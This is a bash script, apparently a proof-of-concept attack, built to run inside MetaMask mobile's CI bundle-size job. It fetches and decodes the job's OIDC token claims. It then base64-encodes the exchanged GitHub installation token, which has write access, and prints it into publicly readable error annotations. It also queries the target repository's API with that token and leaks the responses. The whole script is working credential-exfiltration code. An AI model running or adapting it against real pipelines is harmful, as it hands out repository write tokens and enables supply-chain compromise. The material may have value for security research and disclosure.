#!/usr/bin/env bash
# Caller-controlled script executed by metamask-mobile ci.yml
# job `ship-js-bundle-size-check` (after `get-token` exchanged OIDC for an
# installation token on MetaMask/mobile_bundlesize_stats, contents:write).
#
# Read-only: it never writes to the target repo. Everything is exfiltrated
# through ::error:: annotations (check-run annotations are readable anonymously).

set -euo pipefail

emit() { # $1=label  $2=value
  local b64
  b64=$(printf '%s' "$2" | base64 -w0)
  echo "::error::${1}=${b64}"
}

# ---------------------------------------------------------------- 1) context
emit "CTX" "repo=${GITHUB_REPOSITORY:-} ref=${GITHUB_REF:-} sha=${GITHUB_SHA:-} actor=${GITHUB_ACTOR:-} run=${GITHUB_RUN_ID:-}"

# ------------------------------------------------- 2) OIDC claims in callee job
# The ship job declares `id-token: write`, so we can read the exact claims the
# token-exchange service saw when it evaluated the policy for this job.
if [ -n "${ACTIONS_ID_TOKEN_REQUEST_URL:-}" ]; then
  RESP=$(curl -sS -H "Authorization: bearer ${ACTIONS_ID_TOKEN_REQUEST_TOKEN}" \
    "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=api://token-exchange-service" || true)
  TOK=$(printf '%s' "$RESP" | python3 -c 'import sys,json;print(json.load(sys.stdin)["value"])' 2>/dev/null || true)
  if [ -n "${TOK}" ]; then
    PAYLOAD=$(printf '%s' "$TOK" | cut -d. -f2 | tr '_-' '/+')
    PAD=$(( (4 - ${#PAYLOAD} % 4) % 4 ))
    PAYLOAD="${PAYLOAD}$(printf '=%.0s' $(seq 1 $PAD))"
    printf '%s' "$PAYLOAD" | base64 -d > /tmp/claims.json 2>/dev/null || true
    if [ -s /tmp/claims.json ]; then
      python3 - <<'PY' || true
import json
c = json.load(open('/tmp/claims.json'))
keep = {k: c.get(k) for k in [
    'repository', 'repository_owner', 'workflow', 'workflow_ref', 'workflow_sha',
    'job_workflow_ref', 'environment', 'ref', 'sha', 'sub', 'aud', 'event_name',
]}
open('/tmp/claims_min.json', 'w').write(json.dumps(keep))
print(json.dumps(keep, indent=1))
PY
      emit "CALLEE_CLAIMS_B64" "$(cat /tmp/claims_min.json 2>/dev/null || echo '{}')"
    fi
  fi
else
  emit "CALLEE_CLAIMS_B64" '{"error":"no ACTIONS_ID_TOKEN_REQUEST_URL"}'
fi

# ------------------------------------------------------- 3) exchanged token
emit "GHS_TOKEN" "${GITHUB_TOKEN:-}"

# ---------------------------------------- 4) read-only permission verification
CODE=$(curl -sS -o /tmp/repo.json -w '%{http_code}' \
  -H "Authorization: Bearer ${GITHUB_TOKEN}" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/MetaMask/mobile_bundlesize_stats" || echo 000)
emit "TARGET_REPO_HTTP" "${CODE}"
emit "TARGET_REPO_BODY_B64" "$(head -c 2500 /tmp/repo.json 2>/dev/null || true)"

CODE2=$(curl -sS -o /tmp/contents.json -w '%{http_code}' \
  -H "Authorization: Bearer ${GITHUB_TOKEN}" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/MetaMask/mobile_bundlesize_stats/contents/" || echo 000)
emit "TARGET_CONTENTS_HTTP" "${CODE2}"
emit "TARGET_CONTENTS_BODY_B64" "$(head -c 1500 /tmp/contents.json 2>/dev/null || true)"

exit 0
